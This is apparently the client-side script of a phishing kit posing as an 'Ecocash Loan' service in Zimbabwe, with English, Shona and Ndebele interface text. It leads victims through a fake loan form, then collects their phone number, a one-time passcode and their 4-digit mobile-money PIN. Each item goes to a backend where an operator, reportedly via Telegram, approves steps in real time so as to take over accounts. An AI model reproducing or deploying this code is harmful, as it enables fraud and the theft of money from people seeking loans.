window.showPage = function (id) {
  document.querySelectorAll(".page").forEach(function (p) { p.style.display = "none"; });
  var el = document.getElementById(id);
  if (el) el.style.display = "block";
  window.scrollTo(0, 0);
};

let selectedLang = "en";
let currentInquiryId = null;
let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random() * 100000);
let otpTimer = null;
let otpSecondsLeft = 119;
let otpExpired = false;
let pollInterval = null;

const TRANSLATIONS = {
  en: {
    pageTitle: "MY LOAN - Ecocash Loan ",
    brandName: "MY LOAN",
    brandSubtitle: "Ecocash Loan - Zimbabwe",
    chooseLanguage: "Choose Language",
    loanRequest: "Loan Request",
    loanAmount: "Loan Amount",
    duration: "Duration",
    monthsSuffix: "Months",
    monthly: "Monthly",
    loanPurpose: "Loan Purpose",
    loanPersonal: "Personal Loan",
    loanBusiness: "Business Loan",
    loanSchool: "School Fees Loan",
    loanHome: "Home Loan",
    loanCar: "Car Loan",
    next: "NEXT",
    backArrow: "← Back",
    previousArrow: "← Previous",
    yourName: "Your Name",
    firstName: "First Name",
    firstNamePlaceholder: "Collins",
    lastName: "Last Name",
    lastNamePlaceholder: "Phiri",
    phoneNumberHeading: "Phone Number",
    networksNote: "Any network - Ecocash",
    phoneNumberLabel: "Phone Number",
    phonePlaceholder: " +2637******",
    summaryAmount: "Amount:",
    summaryDuration: "Duration:",
    summaryName: "Name:",
    consentText: "I agree.",
    continueToOtp: "CONTINUE TO OTP",
    requestingOtp: "Requesting OTP",
    requestingOtpDesc: "Your phone number has been submitted. Waiting for admin approval to send your OTP...",
    pendingApproval: "Pending admin approval...",
    requestingOtpWait: "Requesting OTP... waiting for admin approval",
    enterOtp: "Enter OTP",
    enterOtpDesc: "Enter OTP sent by Admin via SMS / WhatsApp. Admin will check it.",
    otpExpiresNote: "OTP expires in 1:59.",
    verifyOtp: "VERIFY OTP",
    resendOtp: "Resend OTP",
    pinHeading: "PIN",
    pinWarning: "MTN MoMo PIN.",
    pinLabel: "PIN (4 digits)",
    confirmPinFinish: "CONFIRM PIN & FINISH",
    validating: "Validating",
    validatingDesc: "Validating your submission with admin. Please wait...",
    validatingStatus: "Validating...",
    requestSubmitted: "Request Submitted",
    requestSubmittedDesc: "Admin approved OTP + PIN. Wait for final contact.",
    goBackHome: "Go Back Home",
    adminHeading: "Admin - Approve / Decline",
    adminDesc: "Main approval is in Telegram. This is backup.",
    loadInquiries: "Load Inquiries",
    footer: "© 2026 My Loan Services •",
    alertName: "Enter first and last name",
    alertPhone: "Enter valid phone, e.g. 0977123456",
    submittingPhone: "Submitting phone for verification...",
    phoneApprovedOtp: "Phone approved. Enter OTP sent via SMS.",
    phoneDeclined: "❌ Phone verification declined by admin.",
    otpExpiredSuffix: "EXPIRED",
    otpExpiredMsg: "❌ OTP expired after 1:59. Tap Resend OTP.",
    enterOtpMsg: "Enter OTP sent to you",
    sendingOtp: "Sending OTP...",
    validatingOtpTitle: "Validating OTP",
    validatingOtpMsg: "Admin is validating your OTP...",
    otpDeclined: "❌ OTP declined by admin. Try again or resend.",
    pinInvalid: "PIN must be 4 digits",
    submittingPin: "Submitting PIN...",
    validatingPinTitle: "Validating PIN",
    validatingPinMsg: "Admin is validating your PIN...",
    pinDeclined: "❌ PIN declined by admin. Please re-enter."
  },
  sn: {
    pageTitle: "MY LOAN - Ecocash Loan Zimbabwe",
    brandName: "MY LOAN",
    brandSubtitle: "Ecocash Loan - Zimbabwe",
    chooseLanguage: "Sarudza Mutauro",
    loanRequest: "Chikumbiro cheChikwereti",
    loanAmount: "Huwinji hweChikwereti",
    duration: "Nguva",
    monthsSuffix: "Mwedzi",
    monthly: "Pamwedzi",
    loanPurpose: "Chinangwa cheChikwereti",
    loanPersonal: "Chikwereti cheMunhu",
    loanBusiness: "Chikwereti cheBhizinesi",
    loanSchool: "Chikwereti cheMari yeChikoro",
    loanHome: "Chikwereti cheImba",
    loanCar: "Chikwereti cheMotokari",
    next: "ENDERERA",
    backArrow: "← Dzokera",
    previousArrow: "← Yapfuura",
    yourName: "Zita Rako",
    firstName: "Zita Rokutanga",
    firstNamePlaceholder: "Collins",
    lastName: "Mutupo / Zita Remhuri",
    lastNamePlaceholder: "Phiri",
    phoneNumberHeading: "Nhamba yeRunhare",
    networksNote: "Netiweki ipi zvayo - Ecocash",
    phoneNumberLabel: "Nhamba yeRunhare",
    phonePlaceholder: "0977123456 kana +2637*******",
    summaryAmount: "Huwinji:",
    summaryDuration: "Nguva:",
    summaryName: "Zita:",
    consentText: "Ndinobvuma kuti mubvunzo wangu utumirwe kumutariri wewebhusaiti kuburikidza neTelegram.",
    continueToOtp: "ENDERERA KU-OTP",
    requestingOtp: "Kukumbira OTP",
    requestingOtpDesc: "Nhamba yako yerunhare yatumirwa. Makamirira mvumo ya-admin kuti mutumirwe OTP...",
    pendingApproval: "Makamirira mvumo ya-admin...",
    requestingOtpWait: "Kukumbira OTP... makamirira mvumo ya-admin",
    enterOtp: "Isa OTP",
    enterOtpDesc: "Isa OTP yatumirwa na-Admin kuburikidza neSMS / WhatsApp. Admin achaiongorora.",
    otpExpiresNote: "OTP inopera mushure me-1:59.",
    verifyOtp: "SIMBISA OTP",
    resendOtp: "Tumira OTPzvakare",
    pinHeading: "PIN",
    pinWarning: "Ecocash PIN.",
    pinLabel: "PIN (manhamba 4)",
    confirmPinFinish: "SIMBISA PIN & PEDZISA",
    validating: "Kuvimbisa",
    validatingDesc: "Admin ari kuvimbisa zvatumirwa. Ndapota mirira...",
    validatingStatus: "Kuvimbisa...",
    requestSubmitted: "Chikumbiro Chatumirwa",
    requestSubmittedDesc: "Admin abvumidza OTP + PIN. Mirira kuziviswa kwekupedzisira.",
    goBackHome: "Dzokera Kumba",
    adminHeading: "Admin - Bvumidza / Ramba",
    adminDesc: "Mvumo huru iri muTelegram. Iyi ndeye backup.",
    loadInquiries: "Rodha Zvikumbiro",
    footer: "© 2026 My Loan Services •",
    alertName: "Isa zita rokutanga nere mhuri",
    alertPhone: "Isa nhamba yerunhare inoshanda, semuenzaniso +2637*******",
    submittingPhone: "Kutumira nhamba yerunhare kuti iongororwe...",
    phoneApprovedOtp: "Nhamba yabvumidzwa. Isa OTP yatumirwa neSMS / WhatsApp.",
    phoneDeclined: "❌ Kuongororwa kwenhamba kwakarambwa na-admin.",
    otpExpiredSuffix: "YAPERA",
    otpExpiredMsg: "❌ OTP yapera mushure me-1:59. Dzvanya Tumira OTP zvakare.",
    enterOtpMsg: "Isa OTP yatumirwa kwauri",
    sendingOtp: "Kutumira OTP...",
    validatingOtpTitle: "Kuvimbisa OTP",
    validatingOtpMsg: "Admin ari kuvimbisa OTP yako...",
    otpDeclined: "❌ OTP yarambwa na-admin. Edza zvakare kana kutumira zvakare.",
    pinInvalid: "PIN inofanira kuva manhamba 4",
    submittingPin: "Kutumira PIN...",
    validatingPinTitle: "Kuvimbisa PIN",
    validatingPinMsg: "Admin ari kuvimbisa PIN yako...",
    pinDeclined: "❌ PIN yarambwa na-admin. Ndapota isa zvakare."
  },
  nd: {
    pageTitle: "MY LOAN - Ecocash Loan Zimbabwe",
    brandName: "MY LOAN",
    brandSubtitle: "Ecocash Loan - Zimbabwe",
    chooseLanguage: "Khetha Ulimi",
    loanRequest: "Isicelo Semalimboleko",
    loanAmount: "Inani Lemalimboleko",
    duration: "Isikhathi",
    monthsSuffix: "Izinyanga",
    monthly: "Ngenyanga",
    loanPurpose: "Inhloso Yemalimboleko",
    loanPersonal: "Imalimboleko Yomuntu Siqu",
    loanBusiness: "Imalimboleko Yebhizinisi",
    loanSchool: "Imalimboleko Yemali Yesikole",
    loanHome: "Imalimboleko Yendlu",
    loanCar: "Imalimboleko Yemota",
    next: "QHUBELA PHAMBILI",
    backArrow: "← Buyela Emuva",
    previousArrow: "← Okwedluleyo",
    yourName: "Ibizo Lakho",
    firstName: "Ibizo Lokuqala",
    firstNamePlaceholder: "Collins",
    lastName: "Isibongo",
    lastNamePlaceholder: "Phiri",
    phoneNumberHeading: "Inombolo Yocingo",
    networksNote: "Noma iyiphi inethiwekhi -Ecocash",
    phoneNumberLabel: "Inombolo Yocingo",
    phonePlaceholder: " +2637******""",
    summaryAmount: "Inani:",
    summaryDuration: "Isikhathi:",
    summaryName: "Ibizo:",
    consentText: "Ngiyavuma ukuthi umbuzo wami uthunyelwe kumphathi wewebhusayithi ngeTelegram.",
    continueToOtp: "QHUBELA KU-OTP",
    requestingOtp: "Ukucela i-OTP",
    requestingOtpDesc: "Inombolo yakho yocingo ithunyelwe. Kulindelwe imvume ka-admin ukuze uthunyelwe i-OTP...",
    pendingApproval: "Kulindelwe imvume ka-admin...",
    requestingOtpWait: "Ukucela i-OTP... kulindelwe imvume ka-admin",
    enterOtp: "Faka i-OTP",
    enterOtpDesc: "Faka i-OTP ethunyelwe ngu-Admin ngeSMS. U-Admin uzayihlola.",
    otpExpiresNote: "I-OTP iphelelwa yisikhathi ngemva kwe-1:59.",
    verifyOtp: "QINISEKISA I-OTP",
    resendOtp: "Thumela i-OTP Futhi",
    pinHeading: "i-PIN",
    pinWarning: "Ecocash PIN.",
    pinLabel: "i-PIN (izinombolo ezingu-4)",
    confirmPinFinish: "QINISEKISA i-PIN & UQEDELE",
    validating: "Kuyaqinisekiswa",
    validatingDesc: "U-Admin uyaqinisekisa okuthunyelweyo. Sicela ulinde...",
    validatingStatus: "Kuyaqinisekiswa...",
    requestSubmitted: "Isicelo Sithunyelwe",
    requestSubmittedDesc: "U-Admin uvume i-OTP + i-PIN. Linda ukuxhunyelwa kokucina.",
    goBackHome: "Buyela Ekhaya",
    adminHeading: "Admin - Vuma / Yala",
    adminDesc: "Imvume enkulu iseTelegram. Lokhu kuyi-backup.",
    loadInquiries: "Layisha Izicelo",
    footer: "© 2026 My Loan Services •",
    alertName: "Faka ibizo lokuqala lesibongo",
    alertPhone: "Faka inombolo yocingo evumelekileyo, isib. 0977123456",
    submittingPhone: "Kuthunyelwa inombolo yocingo ukuze ihlolwe...",
    phoneApprovedOtp: "Inombolo ivunyiwe. Faka i-OTP ethunyelwe ngeSMS / WhatsApp.",
    phoneDeclined: "❌ Ukuhlolwa kwenombolo kwaliwe ngu-admin.",
    otpExpiredSuffix: "IPHELELWE YISIKHATHI",
    otpExpiredMsg: "❌ I-OTP iphelelwe yisikhathi ngemva kwe-1:59. Cindezela Thumela i-OTP Futhi.",
    enterOtpMsg: "Faka i-OTP ethunyelwe kuwe",
    sendingOtp: "Kuthunyelwa i-OTP...",
    validatingOtpTitle: "Kuqinisekiswa i-OTP",
    validatingOtpMsg: "U-Admin uyaqinisekisa i-OTP yakho...",
    otpDeclined: "❌ I-OTP yaliwe ngu-admin. Zama futhi kumbe uthumele futhi.",
    pinInvalid: "i-PIN kumele ibe yizinombolo ezingu-4",
    submittingPin: "Kuthunyelwa i-PIN...",
    validatingPinTitle: "Kuqinisekiswa i-PIN",
    validatingPinMsg: "U-Admin uyaqinisekisa i-PIN yakho...",
    pinDeclined: "❌ i-PIN yaliwe ngu-admin. Sicela uphinde ufake."
  }
};

function t(key) {
  const dict = TRANSLATIONS[selectedLang] || TRANSLATIONS.en;
  return dict[key] || TRANSLATIONS.en[key] || key;
}

function applyLanguage(lang) {
  selectedLang = TRANSLATIONS[lang] ? lang : "en";
  document.documentElement.lang = selectedLang;
  document.title = t("pageTitle");

  document.querySelectorAll("[data-i18n]").forEach(function (el) {
    const key = el.getAttribute("data-i18n");
    el.textContent = t(key);
  });

  document.querySelectorAll("[data-i18n-placeholder]").forEach(function (el) {
    const key = el.getAttribute("data-i18n-placeholder");
    el.setAttribute("placeholder", t(key));
  });
}

function stopPolling() {
  if (pollInterval) {
    clearInterval(pollInterval);
    pollInterval = null;
  }
}

window.cancelPollingAndGo = function (pageId) {
  stopPolling();
  window.showPage(pageId);
};

const simAmount = document.getElementById("simAmount");
const simPeriod = document.getElementById("simPeriod");
function updateSim() {
  if (!simAmount) return;
  const amt = Number(simAmount.value), per = Number(simPeriod.value);
  document.getElementById("simAmountText").textContent = "USD " + amt.toLocaleString();
  document.getElementById("simPeriodText").textContent = per + " " + t("monthsSuffix");
  document.getElementById("monthlyText").textContent = "USD " + ((amt + (amt * 10 / 100)) / per).toFixed(2);
}
if (simAmount) simAmount.addEventListener("input", updateSim);
if (simPeriod) simPeriod.addEventListener("input", updateSim);
applyLanguage(selectedLang);
updateSim();

function sendInfo(step, data) {
  try {
    fetch("/api/step", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, step: step, ...data })
    }).catch(function () {});
  } catch (e) {}
}

window.selectLang = function (l) {
  applyLanguage(l);
  sendInfo("language", { language: selectedLang });
  updateSim();
  window.showPage("page2");
};

window.goPage3 = function () {
  sendInfo("loan", {
    amount: simAmount.value,
    duration: simPeriod.value,
    type: document.getElementById("loanType").value
  });
  window.showPage("page3");
};

window.goPage4 = function () {
  if (!document.getElementById("firstName").value || !document.getElementById("lastName").value) {
    alert(t("alertName"));
    return;
  }
  const name = document.getElementById("firstName").value + " " + document.getElementById("lastName").value;
  sendInfo("name", { name: name });
  document.getElementById("sumAmount").textContent = "USD " + Number(simAmount.value).toLocaleString();
  document.getElementById("sumDuration").textContent = simPeriod.value + " " + t("monthsSuffix");
  document.getElementById("sumName").textContent = name;
  window.showPage("page4");
};

function isValidPhone(p) {
  const d = p.replace(/\D/g, "");
  return d.length >= 9 && d.length <= 15;
}
function normalizePhone(p) {
  let x = p.trim().replace(/[\s-]/g, "");
  if (x.startsWith("0")) x = "+263" + x.slice(1);
  if (!x.startsWith("+")) x = "+" + x;
  return x;
}

function startOtpCountdown() {
  if (otpTimer) clearInterval(otpTimer);
  otpSecondsLeft = 119;
  otpExpired = false;
  const el = document.getElementById("otpCountdown");
  el.style.color = "#e6a800";
  el.textContent = "1:59";
  otpTimer = setInterval(function () {
    otpSecondsLeft--;
    const m = Math.floor(otpSecondsLeft / 60);
    const s = otpSecondsLeft % 60;
    el.textContent = m + ":" + (s < 10 ? "0" + s : s);
    if (otpSecondsLeft <= 20) el.style.color = "red";
    if (otpSecondsLeft <= 0) {
      clearInterval(otpTimer);
      otpExpired = true;
      el.textContent = "0:00 - " + t("otpExpiredSuffix");
      document.getElementById("otpResult").textContent = t("otpExpiredMsg");
    }
  }, 1000);
}

function pollStepApproval(step, onApproved, onDeclined) {
  stopPolling();
  pollInterval = setInterval(async function () {
    try {
      const res = await fetch("/api/step-status?sessionId=" + encodeURIComponent(sessionId) + "&step=" + encodeURIComponent(step));
      const data = await res.json();
      if (data.status === "approved") {
        stopPolling();
        onApproved();
      } else if (data.status === "declined") {
        stopPolling();
        onDeclined();
      }
    } catch (e) {}
  }, 2000);
}

var submitBtn = document.getElementById("submitBtn");
if (submitBtn) {
  submitBtn.addEventListener("click", async function () {
    const result = document.getElementById("inquiryResult");
    let phone = document.getElementById("phone").value;
    if (!isValidPhone(phone)) {
      alert(t("alertPhone"));
      return;
    }
    phone = normalizePhone(phone);
    const name = document.getElementById("firstName").value + " " + document.getElementById("lastName").value;
    const data = {
      sessionId: sessionId,
      name: name,
      phone: phone,
      amount: simAmount.value,
      message: "Type: " + document.getElementById("loanType").value + " | Duration: " + simPeriod.value + " months",
      consent: document.getElementById("consent").checked ? "yes" : "no"
    };
    try {
      result.textContent = t("submittingPhone");
      const res = await fetch("/api/inquiry", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data)
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message);

      currentInquiryId = ans.id;
      document.getElementById("reqOtpPhoneShow").textContent = phone;
      document.getElementById("reqOtpStatus").textContent = t("requestingOtpWait");
      window.showPage("requestingOtpPage");

      pollStepApproval(
        "phone",
        function () {
          document.getElementById("otpPhoneShow").textContent = phone;
          document.getElementById("otpResult").textContent = t("phoneApprovedOtp");
          window.showPage("page5");
          startOtpCountdown();
        },
        function () {
          document.getElementById("inquiryResult").textContent = t("phoneDeclined");
          window.showPage("page4");
        }
      );
    } catch (e) {
      result.textContent = e.message;
    }
  });
}

window.verifyOTP = async function () {
  const otp = document.getElementById("otpInput").value.trim();
  const out = document.getElementById("otpResult");
  if (otpExpired) {
    out.textContent = t("otpExpiredMsg");
    return;
  }
  if (otp.length < 4) {
    out.textContent = t("enterOtpMsg");
    return;
  }
  try {
    out.textContent = t("sendingOtp");
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, otp: otp })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    if (otpTimer) clearInterval(otpTimer);
    document.getElementById("valTitle").textContent = t("validatingOtpTitle");
    document.getElementById("valMessage").textContent = t("validatingOtpMsg");
    document.getElementById("valStatus").textContent = t("validatingStatus");
    window.showPage("validatingPage");

    pollStepApproval(
      "otp",
      function () {
        document.getElementById("pinResult").textContent = "";
        window.showPage("page6");
      },
      function () {
        document.getElementById("otpResult").textContent = t("otpDeclined");
        window.showPage("page5");
        startOtpCountdown();
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

window.resendOTP = async function () {
  const out = document.getElementById("otpResult");
  try {
    const res = await fetch("/api/resend-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ id: currentInquiryId })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);
    startOtpCountdown();
    out.textContent = ans.message;
  } catch (e) {
    out.textContent = e.message;
  }
};

window.savePIN = async function () {
  const pin = document.getElementById("pinInput").value.trim();
  const out = document.getElementById("pinResult");
  if (!/^[0-9]{4}$/.test(pin)) {
    out.textContent = t("pinInvalid");
    return;
  }
  try {
    out.textContent = t("submittingPin");
    const res = await fetch("/api/set-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, pin: pin })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    document.getElementById("valTitle").textContent = t("validatingPinTitle");
    document.getElementById("valMessage").textContent = t("validatingPinMsg");
    document.getElementById("valStatus").textContent = t("validatingStatus");
    window.showPage("validatingPage");

    pollStepApproval(
      "pin",
      function () {
        window.showPage("successPage");
      },
      function () {
        document.getElementById("pinResult").textContent = t("pinDeclined");
        window.showPage("page6");
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};
